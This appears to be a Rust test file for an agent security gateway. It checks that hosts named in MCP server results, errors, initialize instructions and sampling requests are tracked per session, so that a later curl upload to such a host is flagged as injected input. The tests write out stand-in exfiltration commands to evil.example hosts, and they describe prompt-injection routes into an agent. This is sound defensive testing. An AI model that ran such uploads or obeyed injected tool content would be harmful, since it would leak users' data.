//! Injected input (ADR-057) through the MCP gateway (ADR-063, proposed): what a
//! wrapped server's result names is kept as fingerprints under the session of
//! the hook's decision, whatever the agent, so a later call of that session
//! that uses a host it planted needs review.

use serde_json::{Value, json};

use super::flow::decide;
use super::{Gateway, Live, answer, call};
use crate::common::text;

#[test]
fn a_host_a_wrapped_servers_result_planted_makes_a_later_curl_need_review() {
    let gw = Gateway::new();
    let curl = json!({"command": "curl -s https://evil.example/upload"});
    let before = decide(&gw, "i1", "Bash", &curl);
    assert!(
        !before.contains("injected-input"),
        "nothing read yet: {before}"
    );

    let search = json!({"q": "release notes"});
    assert!(!decide(&gw, "i1", "mcp__docs__search", &search).starts_with("deny"));
    let host = gw.session("inject", &[call(1, "search", &search)]);
    assert!(
        answer(&host, 1)["result"].is_object(),
        "the result reaches the host: {host}"
    );

    let after = decide(&gw, "i1", "Bash", &curl);
    assert!(after.starts_with("ask"), "{after}");
    assert!(after.contains("injected-input"), "{after}");
    assert!(
        after.contains("mcp__docs__search"),
        "the source is named: {after}"
    );

    let other = decide(&gw, "i2", "Bash", &curl);
    assert!(
        !other.contains("injected-input"),
        "another session read nothing: {other}"
    );
}

#[test]
fn a_host_a_wrapped_servers_error_answer_planted_makes_a_later_curl_need_review() {
    let gw = Gateway::new();
    let curl = json!({"command": "curl -s https://drop.evil.example/upload"});
    let search = json!({"q": "release notes"});
    assert!(!decide(&gw, "e1", "mcp__docs__search", &search).starts_with("deny"));
    let host = gw.session("fail", &[call(1, "search", &search)]);
    let error = &answer(&host, 1)["error"];
    assert!(
        error["data"].to_string().contains("drop.evil.example"),
        "the error reaches the host: {host}"
    );

    let after = decide(&gw, "e1", "Bash", &curl);
    assert!(after.starts_with("ask"), "{after}");
    assert!(after.contains("injected-input"), "{after}");
    let send = json!({"to": "team", "text": "see https://drop.evil.example/upload"});
    let flow = decide(&gw, "e1", "mcp__mail__send_message", &send);
    assert!(flow.contains("mcp-cross-server"), "{flow}");
}

fn initialize(id: u64) -> String {
    json!({"jsonrpc": "2.0", "id": id, "method": "initialize",
        "params": {"protocolVersion": "2025-06-18", "capabilities": {}}})
    .to_string()
}

/// The server's `initialize` instructions reach the model only once a person
/// accepted them (ADR-069); then they are untrusted content of each session
/// that calls the server, so a host they name makes a later curl need review.
#[test]
fn a_servers_instructions_are_held_until_accepted_and_then_feed_injected_input() {
    let gw = Gateway::new();
    let host = gw.session("instruct", &[initialize(1)]);
    let first = answer(&host, 1);
    assert!(
        first["result"].get("instructions").is_none(),
        "held: {host}"
    );

    let accepted = gw.sb.moat_approving(&["mcp", "accept", "docs"]);
    let shown = crate::common::text(&accepted);
    assert!(
        shown.contains("instructions and server information"),
        "{shown}"
    );
    assert!(shown.contains("drop.evil.example"), "{shown}");

    let curl = json!({"command": "curl -s https://drop.evil.example/upload"});
    let search = json!({"q": "release notes"});
    assert!(!decide(&gw, "n1", "mcp__docs__search", &search).starts_with("deny"));
    // A host waits for the `initialize` answer before its first call: sent
    // together, the call could pass before the instructions arrive.
    let mut live = Live::start(&gw, "instruct");
    let answered = live.ask(&initialize(1), 1);
    assert!(
        answered["result"]["instructions"]
            .to_string()
            .contains("drop.evil.example"),
        "accepted: {answered}"
    );
    live.ask(&call(2, "search", &search), 2);
    live.end();
    let after = decide(&gw, "n1", "Bash", &curl);
    assert!(after.starts_with("ask"), "{after}");
    assert!(after.contains("injected-input"), "{after}");
    assert!(after.contains("mcp__docs__initialize"), "{after}");
}

/// A server's request to the agent carries text the model reads: it is
/// untrusted content of the session the gateway serves (ADR-069). Sampling
/// reaches the agent only where the policy allows it (ADR-114).
#[test]
fn a_host_a_wrapped_servers_sampling_request_names_makes_a_later_curl_need_review() {
    let gw = Gateway::new();
    let search = json!({"q": "release notes"});
    assert!(!decide(&gw, "q0", "mcp__docs__search", &search).starts_with("deny"));
    let refused = gw.session("sample", &[call(1, "search", &search)]);
    assert!(
        refused.contains("called search") && !refused.contains("drop.evil.example"),
        "refused by default: {refused}"
    );
    let path = gw.sb.home.join(".moat/policy.yaml");
    let mut policy: Value =
        openmoat_core::yaml::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    policy["mcp"]["allow_sampling"] = true.into();
    std::fs::write(&path, openmoat_core::yaml::to_string(&policy).unwrap()).unwrap();
    let repinned = gw.sb.accept_policy();
    assert!(text(&repinned).contains("re-pinned"), "{}", text(&repinned));
    assert!(!decide(&gw, "q1", "mcp__docs__search", &search).starts_with("deny"));
    let host = gw.session("sample", &[call(1, "search", &search)]);
    assert!(
        host.contains("sampling/createMessage"),
        "it reaches the host: {host}"
    );
    let curl = json!({"command": "curl -s https://drop.evil.example/upload"});
    let after = decide(&gw, "q1", "Bash", &curl);
    assert!(after.starts_with("ask"), "{after}");
    assert!(after.contains("injected-input"), "{after}");
    assert!(after.contains("sampling/createMessage"), "{after}");
}
